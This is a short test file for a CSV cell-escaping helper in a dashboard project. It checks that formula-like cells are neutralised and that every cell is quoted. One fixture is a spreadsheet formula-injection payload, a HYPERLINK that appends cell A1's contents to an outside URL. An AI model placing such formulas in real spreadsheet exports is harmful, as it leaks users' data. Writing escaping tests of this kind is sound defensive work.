import { expect, it } from "vitest";
import { csvCell } from "@performance-dashboard/shared";

it("neutralizes formula-like audit text and quotes every cell", () => {
  expect(csvCell('=HYPERLINK("http://x/?"&A1,"ok")')).toBe(
    `"'=HYPERLINK(""http://x/?""&A1,""ok"")"`,
  );
  for (const start of ["+", "-", "@", "\t", "\r"])
    expect(csvCell(`${start}cmd`)).toBe(`"'${start}cmd"`);
  // Numbers (including negatives) are data, not formulas.
  expect(csvCell(-5)).toBe('"-5"');
  expect(csvCell("Pressure, high")).toBe('"Pressure, high"');
  expect(csvCell("plain")).toBe('"plain"');
  expect(csvCell(null)).toBe('""');
});

it("writes audit timestamps as ISO text and signatures as JSON", () => {
  expect(csvCell(new Date("2026-12-07T08:00:00Z"))).toBe(
    '"2026-12-07T08:00:00.000Z"',
  );
  expect(csvCell({ meaning: "approved" })).toBe('"{""meaning"":""approved""}"');
});
